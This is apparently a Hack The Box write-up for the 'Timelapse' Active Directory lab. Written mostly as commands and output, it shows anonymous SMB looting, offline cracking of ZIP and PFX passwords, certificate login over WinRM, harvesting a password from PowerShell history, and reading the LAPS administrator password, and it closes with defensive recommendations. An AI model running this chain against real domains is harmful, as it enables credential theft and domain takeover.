# Timelapse — Hack The Box

**Platform:** Hack The Box
**Difficulty:** 🟢 Easy
**OS:** Windows (Active Directory)
**Machine author:** Not confirmed in the screenshots
**Date solved:** 2026
**Techniques:** Anonymous SMB (`guest`) · Password-protected ZIP leaking a `.pfx` certificate · Chained cracking (ZIP → PFX) with John · Certificate-based authentication in WinRM · PowerShell history with a plaintext credential · BloodHound (`ReadLAPSPassword`) · **LAPS** → Administrator

---

## Table of contents
1. [Reconnaissance](#1-reconnaissance)
2. [Enumeration](#2-enumeration)
3. [Initial access](#3-initial-access)
4. [Getting a shell](#4-getting-a-shell)
   - [Privilege escalation](#privilege-escalation--from-legacyy-to-administrator-via-laps)
5. [Post-exploitation and flags](#5-post-exploitation-and-flags)
6. [Lessons learned and defensive recommendations](#6-lessons-learned-and-defensive-recommendations)
7. [Glossary of tools and commands](#7-glossary-of-tools-and-commands)
8. [Attack flow](#8-attack-flow)

---

## 1. Reconnaissance

```bash
ping -c 2 10.129.227.113
```

![](Imagenes/01-ping.png)

🛠️ **`ping -c 2`**: confirms the host responds and, by its TTL (127), that it's Windows.

Full TCP port scan:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.227.113
```

![](Imagenes/02-nmap-allports.png)

🛠️ **Nmap** (`-sS` SYN scan, `-Pn` skip host discovery, `-p-` all ports): a full initial sweep so no service is missed.

```bash
enum-nmap AllPorts
```

![](Imagenes/03-enum-nmap-herramienta-propia.png)

🛠️ **`enum-nmap`**: a custom script that automatically builds the port list (`-p`) for the next scan from Nmap's output.

> 💡 17 open ports, including **53 (DNS), 88 (Kerberos), 135/139/445 (RPC/SMB), 389/636/3268/3269 (LDAP/LDAPS/GC), 464 (kpasswd), 5986 (WinRM over SSL)** — an Active Directory domain controller. Port **5986** (instead of the usual 5985) means WinRM only accepts **TLS-encrypted** connections, which will matter later.

Version and default-script scan:

```bash
nmap -sS -Pn -sCV -T5 -n -p53,88,135,139,389,445,464,593,636,3268,3269,5986,9389,49667,49673,49674,49695 -oN Ports 10.129.227.113
```

![](Imagenes/04-nmap-version-servicios-dominio-timelapse.png)

```
389/tcp open  ldap  Microsoft Windows Active Directory LDAP (Domain: timelapse.htb, Site: Default-First-Site-Name)
5986/tcp open  ssl/wsmans
ssl-cert: Subject: commonName=dc01.timelapse.htb
```

> 💡 Domain **`timelapse.htb`**, domain controller **`DC01`**.

Adding the domain to `/etc/hosts`:

![](Imagenes/05-etc-hosts-timelapse.png)

🛠️ Adding the domain to `/etc/hosts` is needed because Kerberos and much of Windows's services depend on name resolution, not just the IP.

## 2. Enumeration

```bash
kerbrute userenum --dc 10.129.227.113 --domain timelapse.htb /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

![](Imagenes/06-kerbrute-userenum-guest-administrator.png)

🛠️ **Kerbrute**: enumerates valid domain users by abusing Kerberos's responses to pre-authentication requests (AS-REQ), without needing any prior credential.

Only `guest` and `administrator` are confirmed with a generic wordlist — we try anonymous SMB access:

```bash
netexec smb 10.129.227.113 -u 'guest' -p '' --shares
```

![](Imagenes/07-netexec-smb-guest-shares.png)

```
[+] timelapse.htb\guest:
Shares READ
```

> 💡 The **`Shares`** share is readable by `guest` (no password) — genuine anonymous access, not just a null session.

```bash
smbclient //10.129.227.113/Shares -U guest
cd Dev
get winrm_backup.zip
```

![](Imagenes/08-smbclient-shares-guest-descarga-winrm-backup-zip.png)

🛠️ **`smbclient`**: an interactive SMB client similar to FTP. We navigate into the `Dev` subdirectory and download a suggestively-named backup: `winrm_backup.zip`.

## 3. Initial access

The ZIP is password-protected:

```bash
unzip winrm_backup.zip
```

![](Imagenes/09-unzip-winrm-backup-zip-password-incorrecta.png)

```bash
zip2john winrm_backup.zip > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

![](Imagenes/10-zip2john-hash.png)
![](Imagenes/11-john-zip-password-supremelegacy.png)

```
supremelegacy (winrm_backup.zip/legacyy_dev_auth.pfx)
```

🛠️ **What is `zip2john` and why does it work?** It extracts from the encrypted ZIP a representative "hash" of its password, in a format John the Ripper can crack offline against a wordlist — much faster than trying passwords directly against the ZIP itself.

```bash
unzip winrm_backup.zip
```

![](Imagenes/12-unzip-winrm-backup-correcto-pfx.png)

Inside there's a file named **`legacyy_dev_auth.pfx`**:

![](Imagenes/13-busqueda-que-es-pfx.png)

> 💡 **What is a `.pfx` and why does it work?** It's an encrypted container (**PKCS#12** format) that bundles a **digital certificate together with its private key**, protected by its own password — different from the one protecting the ZIP. A certificate like this can be used to **authenticate** to services that accept client-certificate authentication, such as WinRM over SSL.

```bash
pfx2john legacyy_dev_auth.pfx > hashpfx
john --wordlist=/usr/share/wordlists/rockyou.txt hashpfx
```

![](Imagenes/14-pfx2john-john-password-thuglegacy.png)

```
thuglegacy (legacyy_dev_auth.pfx)
```

🛠️ **`pfx2john`**: same idea as `zip2john`, but it extracts the password hash protecting a PKCS#12 container, so John can crack it.

With the PFX password we extract the certificate and private key separately:

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out key.pem -nodes
openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out cert.pem
```

![](Imagenes/15-openssl-pkcs12-extraer-key-cert.png)

🛠️ **`openssl pkcs12`**: converts the `.pfx` container into the PEM formats most Unix/Linux tools expect. `-nocerts` extracts just the private key (`-nodes` leaves it unencrypted), `-nokeys` extracts just the public certificate.

## 4. Getting a shell

```bash
evil-winrm -i 10.129.227.113 -c cert.pem -k key.pem -S
```

![](Imagenes/16-evil-winrm-cert-key-login-legacyy.png)

> 💡 **Why does this work?** WinRM, being configured over SSL (port 5986, which we spotted in the initial scan), accepts **client-certificate authentication** (`-c cert.pem -k key.pem`) instead of username/password. The certificate from the `.pfx` file has the `legacyy` account's identity embedded in it, so simply presenting it (along with its private key) is enough to authenticate as that user — never needing their domain password.

```
cd Desktop
ls
```

![](Imagenes/17-user-txt-legacyy-desktop.png)

`user.txt` (34 bytes) confirmed — first flag. 🔒 *Flag content omitted on purpose.*

## Privilege escalation — from `legacyy` to Administrator via LAPS

We review the user's PowerShell history:

```powershell
(Get-PSReadLineOption).HistorySavePath
cd C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine
type ConsoleHost_history.txt
```

![](Imagenes/18-consolehost-history-password-svc-deploy.png)

```
$p = ConvertTo-SecureString 'E3R$Q62^12p7PLlC%KWaxuaV' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)
```

> 💡 **What is `PSReadLine` and why does it leak credentials?** `PSReadLine` is the module that gives the PowerShell console its persistent command history (like Linux's `.bash_history`), saving **every line typed** in plain text to `ConsoleHost_history.txt`. If a `PSCredential` object was ever built by typing the password directly into the console (instead of with `Get-Credential`, which prompts interactively and doesn't log it to history), that password stays recorded on disk indefinitely. Here, another domain account's password, `svc_deploy`, is exposed this way.

```bash
netexec winrm 10.129.227.113 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV'
```

![](Imagenes/19-netexec-winrm-svc-deploy-pwn3d.png)

```
WINRM-SSL [+] timelapse.htb\svc_deploy:E3R$Q62^12p7PLlC%KWaxuaV (Pwn3d!)
```

We collect the domain with BloodHound using that credential:

```bash
bloodhound-python -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' -d timelapse.htb -ns 10.129.227.113 -c All --zip
```

![](Imagenes/20-bloodhound-python-recoleccion.png)

🛠️ **BloodHound** (`bloodhound-python` collector): maps Active Directory relationships as a graph (groups, ACLs, sessions, delegations) to visually find privilege-escalation paths.

Loading it into the BloodHound UI, `svc_deploy` belongs to the **`LAPS_Readers`** group, which has **`ReadLAPSPassword`** over `DC01`:

![](Imagenes/21-bloodhound-svc-deploy-laps-readers-readlapspassword-dc01.png)

> 💡 **What is LAPS, and why does `ReadLAPSPassword` work?** **LAPS** (Local Administrator Password Solution) is Microsoft's solution for giving each domain machine a distinct, periodically-rotated **local** administrator password, stored encrypted (or in plaintext, in the "legacy" version) in an attribute of the computer's own AD object (`ms-mcs-admpwd` or similar). The **`ReadLAPSPassword`** permission grants a group or user the right to **read** that attribute for a given computer. If `svc_deploy` belongs to `LAPS_Readers`, and that group holds that permission over `DC01`, it can retrieve `DC01`'s local administrator password directly from LDAP — no exploit needed.

We look up the exact command to extract that password:

![](Imagenes/22-busqueda-hacktricks-laps.png)

```bash
netexec ldap 10.129.227.113 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' -M laps
```

![](Imagenes/23-netexec-ldap-laps-password-dc01.png)

```
Computer:DC01$ User: Password:4pc7HB354]N35z2h3,s[X-&#
```

🛠️ **NetExec, `-M laps` module**: queries the domain's computers' LAPS attributes directly over LDAP, visible to the authenticated account, and decrypts/displays the password if the user has read permission.

```bash
netexec winrm 10.129.227.113 -u 'administrator' -p '4pc7HB354]N35z2h3,s[X-&#'
```

![](Imagenes/24-netexec-winrm-administrator-pwn3d.png)

```
WINRM-SSL [+] timelapse.htb\administrator:4pc7HB354]N35z2h3,s[X-&# (Pwn3d!)
```

> 💡 **Why does the "local" password work for the domain Administrator?** A domain controller, as far as LAPS is concerned, is also "a computer" with its own managed local administrator account (`DC01$` → local account). In practice, in many labs and real-world configurations that local administrative account on the DC matches or shares privileges with the full domain's **Administrator** account, so recovering its password amounts to compromising the entire domain.

```bash
evil-winrm -u 'administrator' -p '4pc7HB354]N35z2h3,s[X-&#' -i 10.129.227.113 -S
```

![](Imagenes/25-evil-winrm-administrator-whoami-priv.png)

## 5. Post-exploitation and flags

```
cd C:\Users\TRX\Desktop
ls
```

![](Imagenes/26-evil-winrm-trx-desktop-root-txt.png)

`root.txt` (34 bytes) confirmed on the `TRX` profile's desktop — full, credentialed domain compromise. 🔒 *Flag content omitted on purpose.*

## 6. Lessons learned and defensive recommendations

| Vulnerability | Where | Impact |
|----------------|-------|---------|
| `Shares` SMB share readable anonymously (`guest`) | Port 445 | Leaks a backup containing an authentication certificate |
| Client certificate (`.pfx`) protected by weak, dictionary-crackable passwords (both ZIP and PFX) | `legacyy_dev_auth.pfx` | Enables certificate-based authentication as `legacyy` without knowing their domain password |
| Plaintext credential in the PowerShell history | `ConsoleHost_history.txt` | Leaks the `svc_deploy` account's password |
| Unnecessary membership in the `LAPS_Readers` group | `svc_deploy` | Allows reading the LAPS-managed local administrator password of any in-scope computer, including the DC itself |

- Never leave SMB shares readable anonymously, not even "read-only"; periodically audit what each host shares without authentication.
- Do not store authentication certificates/backups in accessible shares; if unavoidable, use strong, non-dictionary-crackable passwords on both the outer container (ZIP) and the certificate itself (PFX).
- Clear or disable PowerShell history (`Remove-Item (Get-PSReadLineOption).HistorySavePath` or `Set-PSReadLineOption -HistorySaveStyle SaveNothing`) on accounts used for administrative tasks involving sensitive credentials, and prefer interactive `Get-Credential` over building a `PSCredential` with a password typed directly on the command line.
- Strictly restrict membership in groups holding `ReadLAPSPassword` to accounts and computers that genuinely need it — including service accounts in that group effectively exposes every LAPS-managed local administrator password in its scope.

## 7. Glossary of tools and commands

| Tool/Command | What it is | What it was used for here |
|---|---|---|
| `nmap` | Port and service scanner | Discover the 17 open ports, including WinRM over SSL (5986) |
| `kerbrute` | Kerberos-based user enumerator | Confirm `guest` and `administrator` as valid accounts |
| `netexec` (`nxc`) | CrackMapExec's successor | Enumerate anonymous SMB shares, validate credentials, query LAPS over LDAP |
| `smbclient` | Interactive SMB client | Download `winrm_backup.zip` from the `Shares` share |
| `zip2john` / `pfx2john` | Hash extractors for John the Ripper | Turn a ZIP's and a PFX's password protection into an offline-crackable hash |
| John the Ripper | Password-cracking tool | Crack the ZIP's password (`supremelegacy`) and the PFX's (`thuglegacy`) with a wordlist |
| `openssl pkcs12` | Certificate-handling utility | Extract the certificate and private key from the `.pfx` in PEM format |
| `evil-winrm` | Interactive shell over WinRM | Certificate-based authentication as `legacyy`, and password-based as `svc_deploy`/Administrator |
| `bloodhound-python` | AD data collector for BloodHound | Map ACL relationships and discover `svc_deploy`'s membership in `LAPS_Readers` |
| LAPS (Local Administrator Password Solution) | Microsoft's mechanism for managing local admin passwords | The chain's final target: its password, read via `ReadLAPSPassword`, is equivalent to domain Administrator |

## 8. Attack flow

```mermaid
flowchart TD
    A["Enumerate SMB with an\nanonymous/guest session"] --> B{"Any share readable\nwithout authentication?"}
    B -- no --> Z["Look for another vector"]
    B -- yes --> C["Download and review its\ncontent (backups,\ndev files)"]
    C --> D{"Does it contain a\npassword-protected ZIP\nor container?"}
    D -- no --> Z
    D -- yes --> E["Extract the hash and\ncrack it with John"]
    E --> F{"Is the content itself a\n.pfx certificate that's\nalso protected?"}
    F -- yes --> E
    F -- no --> G["Use the obtained\ncredential"]
    G --> H["Authenticate to WinRM\nwith a client certificate"]
    H --> I["Review the user's\nPowerShell history"]
    I --> J{"Does it contain another\naccount's credential?"}
    J -- no --> Z
    J -- yes --> K["Validate the credential and\ncollect the domain\nwith BloodHound"]
    K --> L{"Does the account belong to a\ngroup with ReadLAPSPassword?"}
    L -- no --> Z
    L -- yes --> M["Read the LAPS password of\nthe local administrator\nvia LDAP"]
    M --> N{"Is the target computer\nthe DC itself?"}
    N -- yes --> O["The local password is\nequivalent to the domain\nAdministrator's"]
    O --> P["Full compromise"]
```

> 💡 **Why each step matters:** this machine chains two successive cracks (ZIP → PFX) before reaching real access, and then repeats the same "plaintext leak" pattern seen in other machines in this repository — this time in the command history instead of a configuration file. The final twist is specific to LAPS environments: when the abuse chain's target is the domain controller itself, reading its "local administrator" password is, in practice, reading the entire domain's Administrator password — which is why any `ReadLAPSPassword` permission over a DC deserves the same scrutiny as a `DCSync`.

---

*Written by [Arabot](https://github.com/Caan31) · Hack The Box · CPTS practice · 2026*
